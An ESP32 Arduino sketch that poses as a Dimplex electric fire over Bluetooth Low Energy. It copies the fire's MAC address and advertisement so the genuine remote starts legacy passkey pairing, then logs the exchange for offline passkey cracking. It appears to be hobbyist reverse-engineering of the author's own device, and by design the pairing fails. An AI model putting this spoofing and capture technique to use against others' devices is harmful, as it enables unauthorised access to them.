// FAKE FIRE: impersonates the Dimplex fire (FI2403<Dimplex>) so the original remote
// connects and starts legacy passkey pairing with us. The patched NimBLE prints every
// raw SMP PDU ([SMP RX]/[SMP TX]); after the remote sends Mconfirm + Mrand the passkey
// can be brute-forced offline (crack_legacy.py). We deliberately use a wrong passkey,
// so the pairing fails and nothing is bonded. The real fire must be switched OFF.
#include <Arduino.h>
#include <NimBLEDevice.h>
#include "esp_mac.h"

// The real fire's public address (seen in scans): BT MAC = base MAC + 2
static const uint8_t FIRE_ADDR[6] = {0x00, 0xa0, 0x50, 0xc6, 0x24, 0xa3};

// Captured from the real fire's advertisement:
//   adv:     02 01 06 | 10 09 "FI2403<Dimplex>"
//   scanrsp: 0e ff 45 43 4f 6f 70 74 69 6d 79 73 74 30 31  ("ECOoptimyst01")
static const uint8_t MFG[] = {0x45, 0x43, 0x4f, 0x6f, 0x70, 0x74, 0x69, 0x6d, 0x79, 0x73, 0x74, 0x30, 0x31};

class ServerCB : public NimBLEServerCallbacks {
  void onConnect(NimBLEServer *, NimBLEConnInfo &ci) override {
    Serial.printf("[fake] REMOTE CONNECTED: addr=%s type=%d  idaddr=%s type=%d  handle=%u\n",
                  ci.getAddress().toString().c_str(), ci.getAddress().getType(),
                  ci.getIdAddress().toString().c_str(), ci.getIdAddress().getType(), ci.getConnHandle());
    Serial.printf("[fake] our addr=%s type=%d\n", NimBLEDevice::getAddress().toString().c_str(),
                  NimBLEDevice::getAddress().getType());
    NimBLEDevice::startSecurity(ci.getConnHandle());   // send Security Request -> remote should start pairing
  }
  void onDisconnect(NimBLEServer *, NimBLEConnInfo &, int reason) override {
    Serial.printf("[fake] disconnected reason=%d (0x%x) - advertising again\n", reason, reason);
    NimBLEDevice::startAdvertising();
  }
  uint32_t onPassKeyDisplay() override {
    Serial.println("[fake] stack asked for a passkey to 'display' -> using 000000 (deliberately wrong)");
    return 0;
  }
  void onAuthenticationComplete(NimBLEConnInfo &ci) override {
    Serial.printf("[fake] auth complete encrypted=%d (expected 0)\n", ci.isEncrypted());
  }
};

void setup() {
  Serial.begin(115200); delay(600);
  Serial.println("\nFAKE FIRE starting...");
  uint8_t base[6]; memcpy(base, FIRE_ADDR, 6); base[5] -= 2;
  esp_err_t e = esp_base_mac_addr_set(base);
  Serial.printf("[fake] set base MAC -> %d\n", e);

  NimBLEDevice::init("FI2403<Dimplex>");
  NimBLEDevice::setPower(ESP_PWR_LVL_P9);
  // Mirror the real fire's Pairing Response: IO=DisplayOnly, AuthReq=MITM only (no bond, no SC), no keys
  NimBLEDevice::setSecurityAuth(false, true, false);
  NimBLEDevice::setSecurityIOCap(BLE_HS_IO_DISPLAY_ONLY);
  NimBLEDevice::setSecurityInitKey(0);
  NimBLEDevice::setSecurityRespKey(0);
  Serial.printf("[fake] our address %s type %d\n", NimBLEDevice::getAddress().toString().c_str(),
                NimBLEDevice::getAddress().getType());

  NimBLEServer *srv = NimBLEDevice::createServer();
  srv->setCallbacks(new ServerCB());
  srv->start();

  NimBLEAdvertising *adv = NimBLEDevice::getAdvertising();
  NimBLEAdvertisementData ad, sr;
  ad.setFlags(0x06);
  ad.setName("FI2403<Dimplex>", true);
  sr.setManufacturerData(MFG, sizeof MFG);
  adv->setAdvertisementData(ad);
  adv->setScanResponseData(sr);
  adv->enableScanResponse(true);
  adv->start();
  Serial.println("[fake] advertising as FI2403<Dimplex> - waiting for the remote");
}

void loop() { delay(1000); }
